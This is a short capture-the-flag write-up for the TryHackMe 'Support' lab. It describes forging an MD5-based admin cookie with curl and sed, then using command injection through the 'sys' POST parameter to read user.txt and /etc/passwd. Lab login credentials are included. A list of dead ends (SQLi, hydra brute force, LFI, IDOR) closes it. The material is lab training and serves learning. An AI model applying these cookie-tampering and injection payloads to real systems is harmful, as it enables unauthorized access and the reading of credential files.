# Cookie Tampering + Command Injection — "Support"

**Platform:** TryHackMe (Support) · **Vuln:** weak MD5 auth cookie + POST command injection

## Flag 1 — cookie tamper
Session cookie `isITUser` = `MD5("false")` = `68934a3e9455fa72420237eb05902327`.
Change it to `MD5("true")` = `b326b5062b2f0e69046810717534cb09` to unlock the IT Admin Panel.

Browser cookie edits got **reset on navigation** → do it with curl using a cookie jar:
```bash
curl -c /tmp/s.txt -d 'email=help@support.thm&password=snoopy' http://TARGET/login.php
sed -i 's/isITUser=.*/isITUser=b326b5062b2f0e69046810717534cb09/' /tmp/s.txt
curl -b /tmp/s.txt http://TARGET/dashboard.php
```

## Flag 2 — command injection (`sys` param)
```bash
curl -b /tmp/s.txt -X POST http://TARGET/dashboard.php \
  --data 'sys=date;cat+/home/ubuntu/user.txt'
```
`;` chains your command after the expected one. Also works for `cat /etc/passwd`.

## Dead ends (skip these)
SQLi/sqlmap on login, hydra+rockyou, LFI via `skin` (only loaded `/skins/*.css`),
PHP filter wrappers, IDOR on `/api.php/user/1`.

---

<div align="center">

**Author / Gresa Hisa**

</div>
